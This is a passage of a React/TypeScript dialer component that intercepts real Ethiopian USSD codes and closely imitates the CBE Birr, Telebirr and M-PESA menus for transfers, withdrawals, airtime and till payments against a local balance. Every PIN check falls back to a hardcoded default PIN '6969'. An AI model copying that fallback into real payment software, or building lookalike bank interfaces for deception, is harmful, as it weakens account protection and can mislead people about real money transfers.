            const matchedBank = Object.values(BANK_USSD_CONFIG_MAP).find(
              (cfg) => cfg.cbe847MenuPath === menuPathArg
            );
            const matchedOpt = matchedBank
              ? [
                  ...DIALER_BANK_PAGES.page1,
                  ...DIALER_BANK_PAGES.page2,
                  ...DIALER_BANK_PAGES.page3,
                  ...DIALER_BANK_PAGES.page4,
                  ...DIALER_BANK_PAGES.page5,
                ].find((b) => b.bankId === matchedBank.bankId)
              : undefined;
            if (matchedOpt && accArg.length >= (matchedBank?.minAccountLength ?? 6)) {
              performBankNameLookup(matchedOpt.bankId, matchedOpt.label, accArg, '');
              return;
            }
          }
          setUssdInput('');
          setUssdDraft({
            mode: 'bank',
            target: '',
            amount: '',
            receiverName: '',
            pinEntered: '',
            message: bankPage1Msg,
            okOnly: false,
            inputType: 'number',
          });
          setUssdStage('bank_p1');
          return;
        }

        if (parts[0] === '1' && parts[1] === '5') {
          setUssdInput('');
          setUssdDraft({
            mode: 'wallet',
            target: '',
            amount: '',
            receiverName: '',
            pinEntered: '',
            message: `Select Wallet\n${DIALER_WALLETS.map((w) => `${w.num} ${w.label}`).join('\n')}`,
            okOnly: false,
            inputType: 'number',
          });
          setUssdStage('wallet_select');
          return;
        }

        if (parts[0] === '1' && parts.length === 1) {
          setUssdInput('');
          setUssdDraft({
            mode: 'menu',
            target: '',
            amount: '',
            receiverName: '',
            pinEntered: '',
            message:
              'ይምረጡ\n1 ብር ለመላክ\n2 Transfer to CBE Account\n3 Condominium Loan Repayment\n4 Transfer to Other Bank\n5 Transfer to Other Wallet',
            okOnly: false,
            inputType: 'number',
          });
          setUssdStage('send_type');
          return;
        }

        if (parts[0] === '2') {
          setUssdInput('');
          setUssdDraft({
            mode: 'menu',
            target: '',
            amount: '',
            receiverName: '',
            pinEntered: '',
            message: 'ይምረጡ\n1 Request ATM Withdraw Voucher\n2 ብር ለማውጣት\n3 Apply Cash Out at Branch Vou',
            okOnly: false,
            inputType: 'number',
          });
          setUssdStage('withdraw_menu');
          return;
        }

        if (parts[0] === '3') {
          setUssdInput('');
          setUssdDraft({
            mode: 'airtime',
            target: '',
            amount: '',
            receiverName: '',
            pinEntered: '',
            message: 'Please select MNO\n1.Ethio Telecom\n2.Safaricom',
            okOnly: false,
            inputType: 'number',
          });
          setUssdStage('airtime_mno');
          return;
        }

        if (parts[0] === '4') {
          setUssdInput('');
          setUssdDraft({
            mode: 'till',
            target: '',
            amount: '',
            receiverName: '',
            pinEntered: '',
            message: 'የቲል ቁጥር ያስገቡ',
            okOnly: false,
            inputType: 'number',
          });
          setUssdStage('till_number');
          return;
        }

        setUssdInput('');
        setUssdDraft({
          mode: 'menu',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message:
            'እንኳን ወደ CBE Birr በደህና መጡ (# ቀጣይ)\n1 ብር ለመላክ\n2 ብር ለማውጣት\n3 የአየር ሰዓት ለመሙላት\n4 እቃ',
          okOnly: false,
          inputType: 'text',
        });
        setUssdStage('menu');
        return;
      }

      if (clean === '*127#' || (clean.startsWith('*127*') && clean.endsWith('#'))) {
        void loadBankingState();
        const phoneMatch = clean.match(/(?:\+?251|0)?(9\d{8}|7\d{8})/);
        if (phoneMatch && phoneMatch[1]) {
          performWalletNameLookup('wallet_telebirr', 'Telebirr', `0${phoneMatch[1]}`, '');
          return;
        }
        setUssdInput('');
        setUssdDraft({
          mode: 'wallet',
          walletId: 'wallet_telebirr',
          subLabel: 'Telebirr',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message: 'Enter Telebirr Phone Number',
          okOnly: false,
          inputType: 'number',
        });
        setUssdStage('wallet_phone');
        return;
      }

      if (clean === '*733#' || (clean.startsWith('*733*') && clean.endsWith('#'))) {
        void loadBankingState();
        const mCbe = clean.match(/^\*733\*3\*1\*1\*([0-9]{9,18})(?:\*\d+)?#$/);
        if (mCbe && mCbe[1]) {
          performAccountNameLookup(mCbe[1], '');
          return;
        }
        const mBank = clean.match(/^\*733\*3\*1\*(?:99\*)*(\d{1,2})\*([A-Za-z0-9]{4,24})(?:\*\d+)?#$/);
        if (mBank && mBank[1] && mBank[2] && mBank[1] !== '1') {
          const menuNum = parseInt(mBank[1], 10);
          const matchedBank = Object.values(BANK_USSD_CONFIG_MAP).find(
            (cfg) => cfg.mpesaSupported && cfg.mpesaMenuNumber === menuNum
          );
          const matchedOpt = matchedBank
            ? [
                ...DIALER_BANK_PAGES.page1,
                ...DIALER_BANK_PAGES.page2,
                ...DIALER_BANK_PAGES.page3,
                ...DIALER_BANK_PAGES.page4,
                ...DIALER_BANK_PAGES.page5,
              ].find((b) => b.bankId === matchedBank.bankId)
            : undefined;
          if (matchedOpt) {
            performBankNameLookup(matchedOpt.bankId, matchedOpt.label, mBank[2], '');
            return;
          }
        }
        const mWallet = clean.match(/(?:\+?251|0)?(7\d{8}|9\d{8})/);
        if (mWallet && mWallet[1]) {
          performWalletNameLookup('wallet_mpesa', 'M-PESA', `0${mWallet[1]}`, '');
          return;
        }
        setUssdInput('');
        setUssdDraft({
          mode: 'wallet',
          walletId: 'wallet_mpesa',
          subLabel: 'M-PESA',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message: 'Enter M-PESA Phone Number',
          okOnly: false,
          inputType: 'number',
        });
        setUssdStage('wallet_phone');
        return;
      }

      if (isUssdOrServiceCode(clean)) {
        setDialValue('');
        const bridge = getDialerBridge();
        if (typeof bridge?.dialCarrierUssd === 'function') {
          bridge.dialCarrierUssd(clean);
        } else if (typeof bridge?.dialUSSD === 'function') {
          bridge.dialUSSD(clean);
        } else if (typeof window !== 'undefined') {
          window.location.href = `tel:${clean.replace(/#/g, '%23')}`;
        }
        return;
      }

      // Normal voice call
      const resolvedLabel =
        explicitLabel ||
        allContacts.find((c) => c.phone === clean || normalizeEthPhone(c.phone) === normalizeEthPhone(clean))?.name ||
        clean;
      recordRecentEntry(clean, resolvedLabel, 'outgoing');
      const bridge = getDialerBridge();
      if (typeof bridge?.placeNormalCall === 'function') {
        bridge.placeNormalCall(clean);
        setStandardCallTarget({ target: clean, label: resolvedLabel });
      } else {
        setStandardCallTarget({ target: clean, label: resolvedLabel });
      }
    },
    [
      allContacts,
      balance,
      isDialerLocked,
      loadBankingState,
      performAccountNameLookup,
      performBankNameLookup,
      performPhoneNameLookup,
      performWalletNameLookup,
      recordRecentEntry,
      showUssdAlert,
    ]
  );

  const handleCallPress = () => {
    const raw = dialValue.trim();
    if (!raw) {
      if (mergedRecents.length > 0) {
        setDialValue(mergedRecents[0].target);
      }
      return;
    }
    triggerDialTarget(raw);
  };

  // Handle "Send" inside Samsung One UI USSD Dialog (Matches Exact Screenshot Flows)
  const handleUssdSend = (e?: React.FormEvent) => {
    if (e) e.preventDefault();
    if (lookupBusyRef.current) return;
    const val = ussdInput.trim();

    if (ussdStage === 'alert') {
      closeUssdSession();
      return;
    }

    if (!val) return;
    setUssdInput('');

    const bankPage1Msg = `Select Bank\n${DIALER_BANK_PAGES.page1.map((b) => `${b.num} ${b.label}`).join('\n')}\n8 Next`;
    const bankPage2Msg = `${DIALER_BANK_PAGES.page2.map((b) => `${b.num} ${b.label}`).join('\n')}\n7 Next\n* Back`;
    const bankPage3Msg = `${DIALER_BANK_PAGES.page3.map((b) => `${b.num} ${b.label}`).join('\n')}\n7 Next\n* Back`;
    const bankPage4Msg = `${DIALER_BANK_PAGES.page4.map((b) => `${b.num} ${b.label}`).join('\n')}\n7 Next\n* Back`;
    const bankPage5Msg = `${DIALER_BANK_PAGES.page5.map((b) => `${b.num} ${b.label}`).join('\n')}\n* Back`;

    const enterBankAccountPrompt = (bankOpt: DialerBankOption) => {
      setUssdDraft((prev) => ({
        ...prev,
        mode: 'bank',
        bankId: bankOpt.bankId,
        subLabel: bankOpt.label,
        target: '',
        amount: '',
        receiverName: '',
        pinEntered: '',
        message: `Enter ${bankOpt.label} Account`,
        inputType: 'number',
      }));
      setUssdStage('bank_account');
    };

    if (ussdStage === 'menu') {
      if (val === '1') {
        setUssdDraft({
          mode: 'menu',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message:
            'ይምረጡ\n1 ብር ለመላክ\n2 Transfer to CBE Account\n3 Condominium Loan Repayment\n4 Transfer to Other Bank\n5 Transfer to Other Wallet',
          okOnly: false,
          inputType: 'number',
        });
        setUssdStage('send_type');
      } else if (val === '2') {
        setUssdDraft({
          mode: 'menu',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message: 'ይምረጡ\n1 Request ATM Withdraw Voucher\n2 ብር ለማውጣት\n3 Apply Cash Out at Branch Vou',
          okOnly: false,
          inputType: 'number',
        });
        setUssdStage('withdraw_menu');
      } else if (val === '3') {
        setUssdDraft({
          mode: 'airtime',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message: 'Please select MNO\n1.Ethio Telecom\n2.Safaricom',
          okOnly: false,
          inputType: 'number',
        });
        setUssdStage('airtime_mno');
      } else if (val === '4') {
        setUssdDraft({
          mode: 'till',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message: 'የቲል ቁጥር ያስገቡ',
          okOnly: false,
          inputType: 'number',
        });
        setUssdStage('till_number');
      } else if (val === '#') {
        setUssdDraft({
          mode: 'menu',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message: '5 ክፍያ ለመፈጸም\n6 ወደ CBE አካውንት\n7 የእኔ ሂሳብ\n8 ሌላ ዋሌት (Telebirr / M-PESA)\n0 ተመለስ',
          okOnly: false,
          inputType: 'number',
        });
        setUssdStage('menu_p2');
      } else {
        showUssdAlert('Invalid input! Please try again.');
      }
      return;
    }

    if (ussdStage === 'menu_p2') {
      if (val === '0') {
        setUssdDraft({
          mode: 'menu',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message:
            'እንኳን ወደ CBE Birr በደህና መጡ (# ቀጣይ)\n1 ብር ለመላክ\n2 ብር ለማውጣት\n3 የአየር ሰዓት ለመሙላት\n4 እቃ',
          okOnly: false,
          inputType: 'text',
        });
        setUssdStage('menu');
      } else if (val === '5') {
        setUssdDraft({
          mode: 'till',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message: 'የቲል ቁጥር ያስገቡ',
          okOnly: false,
          inputType: 'number',
        });
        setUssdStage('till_number');
      } else if (val === '6') {
        setUssdDraft({
          mode: 'cbe',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message: 'Enter CBE Bank Account',
          okOnly: false,
          inputType: 'number',
        });
        setUssdStage('cbe_account');
      } else if (val === '7') {
        showUssdAlert(
          `የእርስዎ CBE Birr ቀሪ ሂሳብ: ${balance.toLocaleString('en-US', {
            minimumFractionDigits: 2,
          })} ብር\nAccount: ${userAccount || phoneNumber || 'Active'}`
        );
      } else if (val === '8') {
        setUssdDraft({
          mode: 'wallet',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message: `Select Wallet\n${DIALER_WALLETS.map((w) => `${w.num} ${w.label}`).join('\n')}`,
          okOnly: false,
          inputType: 'number',
        });
        setUssdStage('wallet_select');
      } else {
        showUssdAlert('Invalid input!');
      }
      return;
    }

    if (ussdStage === 'send_type') {
      if (val === '1') {
        setUssdDraft({
          mode: 'phone',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message: 'የተቀባዩን ስልክ ቁጥር ያስገቡ',
          okOnly: false,
          inputType: 'number',
        });
        setUssdStage('phone_target');
      } else if (val === '2') {
        setUssdDraft({
          mode: 'cbe',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message: 'Enter CBE Bank Account',
          okOnly: false,
          inputType: 'number',
        });
        setUssdStage('cbe_account');
      } else if (val === '3') {
        setUssdDraft({
          mode: 'condo',
          target: '',
          amount: '',
          receiverName: 'Condominium Loan Repayment',
          pinEntered: '',
          message: 'Enter Condominium Loan Reference',
          okOnly: false,
          inputType: 'text',
        });
        setUssdStage('condo_ref');
      } else if (val === '4') {
        setUssdDraft({
          mode: 'bank',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message: bankPage1Msg,
          okOnly: false,
          inputType: 'number',
        });
        setUssdStage('bank_p1');
      } else if (val === '5') {
        setUssdDraft({
          mode: 'wallet',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message: `Select Wallet\n${DIALER_WALLETS.map((w) => `${w.num} ${w.label}`).join('\n')}`,
          okOnly: false,
          inputType: 'number',
        });
        setUssdStage('wallet_select');
      } else if (val === '0' || val === '*') {
        setUssdDraft({
          mode: 'menu',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message:
            'እንኳን ወደ CBE Birr በደህና መጡ (# ቀጣይ)\n1 ብር ለመላክ\n2 ብር ለማውጣት\n3 የአየር ሰዓት ለመሙላት\n4 እቃ',
          okOnly: false,
          inputType: 'text',
        });
        setUssdStage('menu');
      } else {
        showUssdAlert('Invalid input!');
      }
      return;
    }

    // ---- Phone Transfer Flow ----
    if (ussdStage === 'phone_target') {
      const cleanPhone = normalizeEthPhone(val);
      if (cleanPhone.length < 9) {
        showUssdAlert('ትክክለኛ ስልክ ቁጥር ያስገቡ');
        return;
      }
      performPhoneNameLookup(cleanPhone, '');
      return;
    }

    if (ussdStage === 'phone_amount') {
      const amtNum = parseFloat(val);
      if (isNaN(amtNum) || amtNum <= 0) {
        showUssdAlert('ትክክለኛ የገንዘብ መጠን ያስገቡ');
        return;
      }
      if (amtNum > balance) {
        showUssdAlert('በቂ ቀሪ ሂሳብ የለዎትም! (Insufficient Balance)');
        return;
      }
      setUssdDraft((prev) => ({
        ...prev,
        amount: val,
        message: 'የሚስጥር ቁጥር ያስገቡ',
        inputType: 'number',
      }));
      setUssdStage('phone_pin');
      return;
    }

    if (ussdStage === 'phone_pin') {
      if (val !== (userPin || '6969')) {
        showUssdAlert('የተሳሳተ የሚስጥር ቁጥር (Incorrect PIN)');
        return;
      }
      setUssdDraft((prev) => ({
        ...prev,
        pinEntered: val,
        message: `ገንዘብ ለመላክ ያረጋግጡ::የገንዘብ መጠን ${prev.amount} ብር ለ ${prev.receiverName ? `${prev.receiverName} (${prev.target})` : `ስ.ቁ ${prev.target}`}\n1. ቀጥል\n0. አቋርጥ`,
        inputType: 'number',
      }));
      setUssdStage('phone_confirm');
      return;
    }

    if (ussdStage === 'phone_confirm') {
      if (val === '0') {
        closeUssdSession();
        return;
      }
      if (val === '1') {
        executeDialerTransfer('phone', ussdDraft.target, ussdDraft.amount, ussdDraft.receiverName);
        return;
      }
      showUssdAlert('Invalid input!');
      return;
    }

    // ---- CBE Account Transfer Flow ----
    if (ussdStage === 'cbe_account') {
      const cleanAcc = val.replace(/\D/g, '');
      if (cleanAcc.length < 9) {
        showUssdAlert('Invalid CBE Bank Account number');
        return;
      }
      performAccountNameLookup(cleanAcc, '');
      return;
    }

    if (ussdStage === 'cbe_name_fallback') {
      const manualName = val.trim();
      if (manualName.length < 2) {
        showUssdAlert('Invalid Account Holder Name');
        return;
      }
      setUssdDraft((prev) => ({
        ...prev,
        receiverName: manualName,
        message: `AccountName : ${manualName}\nBank Account : ${prev.target}\n1 OK\n0 Cancel`,
        inputType: 'number',
      }));
      setUssdStage('cbe_confirm');
      return;
    }

    if (ussdStage === 'cbe_confirm') {
      if (val === '0') {
        closeUssdSession();
        return;
      }
      if (val === '1') {
        if (ussdDraft.amount && parseFloat(ussdDraft.amount) > 0) {
          setUssdDraft((prev) => ({
            ...prev,
            message: 'Enter PIN',
            inputType: 'number',
          }));
          setUssdStage('cbe_pin');
        } else {
          setUssdDraft((prev) => ({
            ...prev,
            message: 'Enter amount',
            inputType: 'number',
          }));
          setUssdStage('cbe_amount');
        }
        return;
      }
      showUssdAlert('Invalid input!');
      return;
    }

    if (ussdStage === 'cbe_amount') {
      const amtNum = parseFloat(val);
      if (isNaN(amtNum) || amtNum <= 0) {
        showUssdAlert('Invalid amount');
        return;
      }
      if (amtNum > balance) {
        showUssdAlert('በቂ ቀሪ ሂሳብ የለዎትም! (Insufficient Balance)');
        return;
      }
      setUssdDraft((prev) => ({
        ...prev,
        amount: val,
        message: 'Enter PIN',
        inputType: 'number',
      }));
      setUssdStage('cbe_pin');
      return;
    }

    if (ussdStage === 'cbe_pin') {
      if (val !== (userPin || '6969')) {
        showUssdAlert('የተሳሳተ የሚስጥር ቁጥር (Incorrect PIN)');
        return;
      }
      executeDialerTransfer('cbe', ussdDraft.target, ussdDraft.amount, ussdDraft.receiverName);
      return;
    }

    // ---- Option 1 -> 3: Condominium Loan Repayment ----
    if (ussdStage === 'condo_ref') {
      if (val.length < 3) {
        showUssdAlert('Invalid reference number');
        return;
      }
      setUssdDraft((prev) => ({
        ...prev,
        target: val,
        message: 'Enter amount',
        inputType: 'number',
      }));
      setUssdStage('condo_amount');
      return;
    }

    if (ussdStage === 'condo_amount') {
      const amtNum = parseFloat(val);
      if (isNaN(amtNum) || amtNum <= 0) {
        showUssdAlert('Invalid amount');
        return;
      }
      if (amtNum > balance) {
        showUssdAlert('በቂ ቀሪ ሂሳብ የለዎትም! (Insufficient Balance)');
        return;
      }
      setUssdDraft((prev) => ({
        ...prev,
        amount: val,
        message: 'Enter PIN',
        inputType: 'number',
      }));
      setUssdStage('condo_pin');
      return;
    }

    if (ussdStage === 'condo_pin') {
      if (val !== (userPin || '6969')) {
        showUssdAlert('የተሳሳተ የሚስጥር ቁጥር (Incorrect PIN)');
        return;
      }
      setUssdDraft((prev) => ({
        ...prev,
        pinEntered: val,
        message: `Condominium Loan Repayment\nRef : ${prev.target}\nAmount : ${prev.amount} ETB\n1 OK\n0 Cancel`,
        inputType: 'number',
      }));
      setUssdStage('condo_confirm');
      return;
    }

    if (ussdStage === 'condo_confirm') {
      if (val === '0') {
        closeUssdSession();
        return;
      }
      if (val === '1') {
        executeDialerTransfer('condo', ussdDraft.target, ussdDraft.amount, 'Condominium Loan Repayment');
        return;
      }
      showUssdAlert('Invalid input!');
      return;
    }

    // ---- Option 1 -> 4: Select Bank (All 29 Banks across Authentic 5 Pages) ----
    if (ussdStage === 'bank_p1') {
      if (val === '8') {
        setUssdDraft((prev) => ({ ...prev, message: bankPage2Msg, inputType: 'text' }));
        setUssdStage('bank_p2');
        return;
      }
      const opt = DIALER_BANK_PAGES.page1.find((b) => b.num === val);
      if (opt) {
        enterBankAccountPrompt(opt);
        return;
      }
      showUssdAlert('Invalid input!');
      return;
    }

    if (ussdStage === 'bank_p2') {
      if (val === '*') {
        setUssdDraft((prev) => ({ ...prev, message: bankPage1Msg, inputType: 'number' }));
        setUssdStage('bank_p1');
        return;
      }
      if (val === '7') {
        setUssdDraft((prev) => ({ ...prev, message: bankPage3Msg, inputType: 'text' }));
        setUssdStage('bank_p3');
        return;
      }
      const opt = DIALER_BANK_PAGES.page2.find((b) => b.num === val);
      if (opt) {
        enterBankAccountPrompt(opt);
        return;
      }
      showUssdAlert('Invalid input!');
      return;
    }

    if (ussdStage === 'bank_p3') {
      if (val === '*') {
        setUssdDraft((prev) => ({ ...prev, message: bankPage2Msg, inputType: 'text' }));
        setUssdStage('bank_p2');
        return;
      }
      if (val === '7') {
        setUssdDraft((prev) => ({ ...prev, message: bankPage4Msg, inputType: 'text' }));
        setUssdStage('bank_p4');
        return;
      }
      const opt = DIALER_BANK_PAGES.page3.find((b) => b.num === val);
      if (opt) {
        enterBankAccountPrompt(opt);
        return;
      }
      showUssdAlert('Invalid input!');
      return;
    }

    if (ussdStage === 'bank_p4') {
      if (val === '*') {
        setUssdDraft((prev) => ({ ...prev, message: bankPage3Msg, inputType: 'text' }));
        setUssdStage('bank_p3');
        return;
      }
      if (val === '7') {
        setUssdDraft((prev) => ({ ...prev, message: bankPage5Msg, inputType: 'text' }));
        setUssdStage('bank_p5');
        return;
      }
      const opt = DIALER_BANK_PAGES.page4.find((b) => b.num === val);
      if (opt) {
        enterBankAccountPrompt(opt);
        return;
      }
      showUssdAlert('Invalid input!');
      return;
    }

    if (ussdStage === 'bank_p5') {
      if (val === '*') {
        setUssdDraft((prev) => ({ ...prev, message: bankPage4Msg, inputType: 'text' }));
        setUssdStage('bank_p4');
        return;
      }
      const opt = DIALER_BANK_PAGES.page5.find((b) => b.num === val);
      if (opt) {
        enterBankAccountPrompt(opt);
        return;
      }
      showUssdAlert('Invalid input!');
      return;
    }

    if (ussdStage === 'bank_account') {
      const cleanAcc = val.replace(/[^0-9a-zA-Z]/g, '');
      const bankId = ussdDraft.bankId || '';
      const bankLabel = ussdDraft.subLabel || 'Other Bank';
      const minLen = BANK_USSD_CONFIG_MAP[bankId]?.minAccountLength ?? 5;
      if (cleanAcc.length < minLen) {
        showUssdAlert('Invalid account number');
        return;
      }
      performBankNameLookup(bankId, bankLabel, cleanAcc, '');
      return;
    }

    if (ussdStage === 'bank_name') {
      if (val.length < 2) {
        showUssdAlert('Enter Receiver Name');
        return;
      }
      setUssdDraft((prev) => ({
        ...prev,
        receiverName: val,
        message: 'Enter amount',
        inputType: 'number',
      }));
      setUssdStage('bank_amount');
      return;
    }

    if (ussdStage === 'bank_amount') {
      const amtNum = parseFloat(val);
      if (isNaN(amtNum) || amtNum <= 0) {
        showUssdAlert('Invalid amount');
        return;
      }
      if (amtNum > balance) {
        showUssdAlert('በቂ ቀሪ ሂሳብ የለዎትም! (Insufficient Balance)');
        return;
      }
      setUssdDraft((prev) => ({
        ...prev,
        amount: val,
        message: 'Enter PIN',
        inputType: 'number',
      }));
      setUssdStage('bank_pin');
      return;
    }

    if (ussdStage === 'bank_pin') {
      if (val !== (userPin || '6969')) {
        showUssdAlert('የተሳሳተ የሚስጥር ቁጥር (Incorrect PIN)');
        return;
      }
      setUssdDraft((prev) => ({
        ...prev,
        pinEntered: val,
        message: `Transfer to ${prev.subLabel}\nAccount : ${prev.target}\nName : ${prev.receiverName}\nAmount : ${prev.amount} ETB\n1 OK\n0 Cancel`,
        inputType: 'number',
      }));
      setUssdStage('bank_confirm');
      return;
    }

    if (ussdStage === 'bank_confirm') {
      if (val === '0') {
        closeUssdSession();
        return;
      }
      if (val === '1') {
        executeDialerTransfer(
          'bank',
          ussdDraft.target,
          ussdDraft.amount,
          ussdDraft.receiverName,
          ussdDraft.subLabel,
          ussdDraft.bankId
        );
        return;
      }
      showUssdAlert('Invalid input!');
      return;
    }

    // ---- Option 1 -> 5 (or *127# / *733#): Other Wallets (Telebirr / M-PESA) ----
    if (ussdStage === 'wallet_select') {
      const wOpt = DIALER_WALLETS.find((w) => w.num === val);
      if (!wOpt) {
        showUssdAlert('Invalid input!');
        return;
      }
      setUssdDraft({
        mode: 'wallet',
        walletId: wOpt.id,
        subLabel: wOpt.label,
        target: '',
        amount: '',
        receiverName: '',
        pinEntered: '',
        message: `Enter ${wOpt.label} Phone Number`,
        okOnly: false,
        inputType: 'number',
      });
      setUssdStage('wallet_phone');
      return;
    }

    if (ussdStage === 'wallet_phone') {
      const cleanPhone = normalizeEthPhone(val);
      if (cleanPhone.length < 9) {
        showUssdAlert('ትክክለኛ ስልክ ቁጥር ያስገቡ');
        return;
      }
      performWalletNameLookup(
        ussdDraft.walletId || 'wallet_telebirr',
        ussdDraft.subLabel || 'Telebirr',
        cleanPhone,
        ''
      );
      return;
    }

    if (ussdStage === 'wallet_amount') {
      const amtNum = parseFloat(val);
      if (isNaN(amtNum) || amtNum <= 0) {
        showUssdAlert('ትክክለኛ የገንዘብ መጠን ያስገቡ');
        return;
      }
      if (amtNum > balance) {
        showUssdAlert('በቂ ቀሪ ሂሳብ የለዎትም! (Insufficient Balance)');
        return;
      }
      setUssdDraft((prev) => ({
        ...prev,
        amount: val,
        message: 'የሚስጥር ቁጥር ያስገቡ',
        inputType: 'number',
      }));
      setUssdStage('wallet_pin');
      return;
    }

    if (ussdStage === 'wallet_pin') {
      if (val !== (userPin || '6969')) {
        showUssdAlert('የተሳሳተ የሚስጥር ቁጥር (Incorrect PIN)');
        return;
      }
      setUssdDraft((prev) => ({
        ...prev,
        pinEntered: val,
        message: `Transfer to ${prev.subLabel || 'Wallet'}\nPhone : ${prev.target}${prev.receiverName ? `\nName : ${prev.receiverName}` : ''}\nAmount : ${prev.amount} ETB\n1 OK\n0 Cancel`,
        inputType: 'number',
      }));
      setUssdStage('wallet_confirm');
      return;
    }

    if (ussdStage === 'wallet_confirm') {
      if (val === '0') {
        closeUssdSession();
        return;
      }
      if (val === '1') {
        executeDialerTransfer(
          'wallet',
          ussdDraft.target,
          ussdDraft.amount,
          ussdDraft.receiverName,
          ussdDraft.subLabel,
          ussdDraft.walletId
        );
        return;
      }
      showUssdAlert('Invalid input!');
      return;
    }

    // ---- Option 2: Withdraw Money Menu (ATM Voucher / Agent Cash Out / Branch Voucher) ----
    if (ussdStage === 'withdraw_menu') {
      if (val === '1') {
        setUssdDraft({
          mode: 'withdraw_atm',
          target: 'ATM',
          amount: '',
          receiverName: 'ATM Cash Out',
          pinEntered: '',
          message: 'የገንዘብ መጠን',
          inputType: 'number',
        });
        setUssdStage('withdraw_amount');
      } else if (val === '2') {
        setUssdDraft({
          mode: 'withdraw_agent',
          target: '',
          amount: '',
          receiverName: 'Agent Cash Out',
          pinEntered: '',
          message: 'የወኪል ቁጥር ያስገቡ (Agent Code)',
          inputType: 'number',
        });
        setUssdStage('withdraw_agent');
      } else if (val === '3') {
        setUssdDraft({
          mode: 'withdraw_branch',
          target: 'Branch',
          amount: '',
          receiverName: 'Branch Cash Out',
          pinEntered: '',
          message: 'የገንዘብ መጠን',
          inputType: 'number',
        });
        setUssdStage('withdraw_amount');
      } else {
        showUssdAlert('Invalid input!');
      }
      return;
    }

    if (ussdStage === 'withdraw_agent') {
      const cleanCode = val.replace(/\D/g, '');
      if (cleanCode.length < 3) {
        showUssdAlert('ትክክለኛ የወኪል ቁጥር ያስገቡ');
        return;
      }
      setUssdDraft((prev) => ({
        ...prev,
        target: cleanCode,
        message: 'የገንዘብ መጠን',
        inputType: 'number',
      }));
      setUssdStage('withdraw_amount');
      return;
    }

    if (ussdStage === 'withdraw_amount') {
      const amtNum = parseFloat(val);
      if (isNaN(amtNum) || amtNum <= 0) {
        showUssdAlert('ትክክለኛ የገንዘብ መጠን ያስገቡ');
        return;
      }
      if (amtNum > balance) {
        showUssdAlert('በቂ ቀሪ ሂሳብ የለዎትም! (Insufficient Balance)');
        return;
      }
      setUssdDraft((prev) => ({
        ...prev,
        amount: val,
        message: 'የሚስጥር ቁጥር ያስገቡ',
        inputType: 'number',
      }));
      setUssdStage('withdraw_pin');
      return;
    }

    if (ussdStage === 'withdraw_pin') {
      if (val !== (userPin || '6969')) {
        showUssdAlert('የተሳሳተ የሚስጥር ቁጥር (Incorrect PIN)');
        return;
      }
      setUssdDraft((prev) => ({
        ...prev,
        pinEntered: val,
        message: `${prev.receiverName}\nመጠን ${prev.amount} ብር (${prev.target})\n1. ቀጥል\n0. አቋርጥ`,
        inputType: 'number',
      }));
      setUssdStage('withdraw_confirm');
      return;
    }

    if (ussdStage === 'withdraw_confirm') {
      if (val === '0') {
        closeUssdSession();
        return;
      }
      if (val === '1') {
        executeDialerTransfer(
          ussdDraft.mode as 'withdraw_atm' | 'withdraw_agent' | 'withdraw_branch',
          ussdDraft.target,
          ussdDraft.amount,
          ussdDraft.receiverName
        );
        return;
      }
      showUssdAlert('Invalid input!');
      return;
    }

    // ---- Option 3: Airtime Top-up (MNO Selection: Ethio Telecom / Safaricom) ----
    if (ussdStage === 'airtime_mno') {
      if (val === '1' || val === '2') {
        const mnoName = val === '1' ? 'Ethio Telecom' : 'Safaricom';
        setUssdDraft({
          mode: 'airtime',
          target: '',
          amount: '',
          receiverName: `${mnoName} Airtime`,
          pinEntered: '',
          subLabel: mnoName,
          message: `Input ${mnoName} Phone Number`,
          inputType: 'number',
        });
        setUssdStage('airtime_phone');
        return;
      }
      showUssdAlert('Invalid input!');
      return;
    }

    if (ussdStage === 'airtime_phone') {
      const cleanPhone = normalizeEthPhone(val);
      if (cleanPhone.length < 9) {
        showUssdAlert('Please input a valid phone number');
        return;
      }
      setUssdDraft((prev) => ({
        ...prev,
        target: cleanPhone,
        message: 'የገንዘብ መጠን',
        inputType: 'number',
      }));
      setUssdStage('airtime_amount');
      return;
    }

    if (ussdStage === 'airtime_amount') {
      const amtNum = parseFloat(val);
      if (isNaN(amtNum) || amtNum <= 0) {
        showUssdAlert('ትክክለኛ የገንዘብ መጠን ያስገቡ');
        return;
      }
      if (amtNum > balance) {
        showUssdAlert('በቂ ቀሪ ሂሳብ የለዎትም! (Insufficient Balance)');
        return;
      }
      setUssdDraft((prev) => ({
        ...prev,
        amount: val,
        message: 'የሚስጥር ቁጥር ያስገቡ',
        inputType: 'number',
      }));
      setUssdStage('airtime_pin');
      return;
    }

    if (ussdStage === 'airtime_pin') {
      if (val !== (userPin || '6969')) {
        showUssdAlert('የተሳሳተ የሚስጥር ቁጥር (Incorrect PIN)');
        return;
      }
      setUssdDraft((prev) => ({
        ...prev,
        pinEntered: val,
        message: `${prev.subLabel} Airtime ${prev.amount} ብር ለ ${prev.target}\n1. ቀጥል\n0. አቋርጥ`,
        inputType: 'number',
      }));
      setUssdStage('airtime_confirm');
      return;
    }

    if (ussdStage === 'airtime_confirm') {
      if (val === '0') {
        closeUssdSession();
        return;
      }
      if (val === '1') {
        executeDialerTransfer(
          'airtime',
          ussdDraft.target,
          ussdDraft.amount,
          ussdDraft.receiverName,
          ussdDraft.subLabel
        );
        return;
      }
      showUssdAlert('Invalid input!');
      return;
    }

    // ---- Option 4 (እቃ): Merchant / Till Payment ----
    if (ussdStage === 'till_number') {
      const cleanTill = val.replace(/\D/g, '');
      if (cleanTill.length < 3) {
        showUssdAlert('ትክክለኛ የቲል ቁጥር ያስገቡ');
        return;
      }
